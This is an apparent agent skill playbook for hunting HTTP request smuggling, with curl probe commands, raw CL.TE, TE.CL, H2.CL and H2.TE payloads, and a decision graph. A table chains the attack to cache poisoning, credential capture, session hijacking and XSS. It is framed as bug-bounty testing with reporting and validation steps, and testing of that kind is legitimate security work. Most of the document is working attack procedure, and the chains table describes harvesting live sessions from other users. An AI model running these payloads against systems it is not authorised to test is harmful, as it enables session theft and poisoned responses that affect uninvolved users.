---
name: hunt-http-smuggling
description: "Hunt HTTP request smuggling (CL.TE, TE.CL, H2.CL, H2.TE). Front-end proxy and back-end server disagree on request boundaries (Content-Length vs Transfer-Encoding). CL.TE: front uses CL, back uses TE. TE.CL: opposite. H2.CL/T.E: HTTP/2 downgrade to HTTP/1.1 back-end. Use Burp HTTP Request Smuggler, smuggler.py, h2csmuggler. Confirm via time-delay (30s) or cache poisoning/credential theft validation. Target CDN+origin stacks, load balancers, WAF bypass."
sources: hackerone_public, cve_database, portswigger_research, public_research
report_count: 12
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "front-end proxy serves HTTP/1.1 with Content-Length header"
  - "back-end expects Transfer-Encoding: chunked"
  - "target uses CDN + origin architecture or load balancer"
  - "target serves both HTTP/1.1 and HTTP/2 (H2 downgrade possible)"
requires:
  - "target has front-end proxy and back-end server with differing CL/TE parsing"
  - "target accepts HTTP/1.1 requests with keep-alive connections"
skip_if:
  - "front-end is Nginx ≥1.21, Caddy 2.x, Envoy ≥1.20 (RFC-strict, rejects CL+TE)"
  - "front-end returns HTTP 400 on CL+TE payloads"
related_skills:
  hunt-cache-poison: "smuggling enables cache poisoning chains"
  hunt-auth-bypass: "smuggled internal-path requests bypass front-end auth"
  hunt-idor: "smuggling attaches next user's cookies to attacker request"
  hunt-xss: "smuggled payload reflected in next victim's response"
  security-arsenal: "use HTTP Request Smuggler, smuggler.py, h2csmuggler"
  triage-validation: "verify cross-client impact before reporting"

## GRAPH

### 1. PROBE_CL_TE
 type: probe
 action: "Send CL.TE smuggling payload to target"
 run: |
   curl -v -X POST "https://$TARGET/$ENDPOINT" \
     -H "Content-Length: 13" \
     -H "Transfer-Encoding: chunked" \
     -H "Connection: keep-alive" \
     -d "SMUGGLED"
 pass: "Response shows backend waiting (delay >5s) or 200 with smuggled content" → 2. PROBE_TE_CL
 fail: "Immediate 400/411/413 or no delay" → 5. NOT_VULNERABLE
 note: "Classic CL.TE: front-end reads 13 bytes, backend reads chunked"

### 2. PROBE_TE_CL
 type: probe
 action: "Send TE.CL smuggling payload to target"
 run: |
   curl -v -X POST "https://$TARGET/$ENDPOINT" \
     -H "Transfer-Encoding: chunked" \
     -H "Content-Length: 0" \
     -H "Connection: keep-alive" \
     -d ""
 pass: "Response shows backend waiting or smuggled request processed" → 3. DETECT_DELAY
 fail: "Immediate 400/411" → 5. NOT_VULNERABLE
 note: "TE.CL: front-end reads chunked, backend expects CL"

### 3. DETECT_DELAY
 type: detect
 action: "Time-delay confirmation: send smuggled GET with 30s timeout"
 run: |
   curl -m 30 -v -X GET "https://$TARGET/$ENDPOINT" \
     -H "Transfer-Encoding: chunked" \
     -H "Content-Length: 0" \
     -H "Connection: keep-alive" \
     -d ""
 pass: "curl exits with timeout, next legitimate request delayed" → 4. VALIDATE_CHAIN
 fail: "Immediate response, no delay" → 5. NOT_VULNERABLE
 note: "Delayed response indicates smuggled request queued on backend"

### 4. VALIDATE_CHAIN
 type: validate
 action: "Validate exploitable chain: cache poisoning or credential capture"
 run: |
   # Cache poisoning: smuggle request to /api/echo reflecting response
   curl -v -X GET "https://$TARGET/api/echo" \
     -H "Transfer-Encoding: chunked" \
     -H "Content-Length: 0" \
     -H "X-Forwarded-For: 127.0.0.1" \
     -d ""
   # Wait for cache TTL, then request same URL as victim
   curl -s "https://$TARGET/api/echo"
 pass: "Cache reflects smuggled payload OR response contains next user's cookies/auth headers" → 6. WRITE_FINDING
 fail: "No cache reflection, no credential exposure" → 5. NOT_VULNERABLE
 note: "Must confirm cross-client impact (different session)"

### 5. NOT_VULNERABLE
 type: report
 severity: none
 action: "Target hardened against HTTP smuggling. Record and move on."

### 6. WRITE_FINDING
 type: report
 severity: Critical
 title: "HTTP Request Smuggling - {method} via {vector}"
 evidence:
   - "Payload and response demonstrating boundary confusion"
   - "Time-delay confirmation (≥5s delay between requests)"
   - "Cache poisoning or credential capture proof"
   - "Front-end Server header indicating vulnerable proxy"
 note: "Severity may be High if leads to auth bypass or credential theft; Medium for cache poisoning only"

## PAYLOADS

### CL.TE (Content-Length front, Transfer-Encoding back)
```
POST / HTTP/1.1
Host: $TARGET
Content-Length: 13
Transfer-Encoding: chunked
Connection: keep-alive

0

SMUGGLED
```

### TE.CL (Transfer-Encoding front, Content-Length back)
```
POST / HTTP/1.1
Host: $TARGET
Transfer-Encoding: chunked
Content-Length: 0
Connection: keep-alive

0

SMUGGLED
```

### H2.CL (HTTP/2 downgrade)
```
:method: POST
:path: /$ENDPOINT
:authority: $TARGET
content-length: 13
transfer-encoding: chunked

0
SMUGGLED
```

### H2.TE (HTTP/2 downgrade TE)
```
:method: POST
:path: /$ENDPOINT
:authority: $TARGET
transfer-encoding: chunked
content-length: 0

0
SMUGGLED
```

## VALIDATION

Before reporting, confirm ALL three:
1. Smuggled request is processed by a different client session (cross-client impact)
2. Time-delay or cache/credential validation demonstrates exploitation beyond local parser disagreement
3. Evidence shows the front-end proxy and back-end disagree on request boundaries (different Server header or response patterns)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| HTTP smuggling → cache poisoning | hunt-cache-poison | Stored XSS at scale via poisoned response |
| HTTP smuggling → credential capture | hunt-credential-theft | Harvest live sessions from multiple users |
| HTTP smuggling → internal route access | hunt-auth-bypass | Bypass front-end ACL to reach admin endpoints |
| HTTP smuggling → IDOR via next user's cookies | hunt-idor | Hijack victim's session via smuggled request |
| HTTP smuggling → reflected XSS | hunt-xss | Inject XSS into next victim's response |

## REFERENCES

- PortSwigger Research: HTTP Request Smuggling (James Kettle)
- CVE-2021-40346 (HAProxy)
- HackerOne Public Reports: HTTP Smuggling findings
- CVE Database entries for HTTP request smuggling variants
- CDN vendor security advisories (Cloudflare, Akamai)
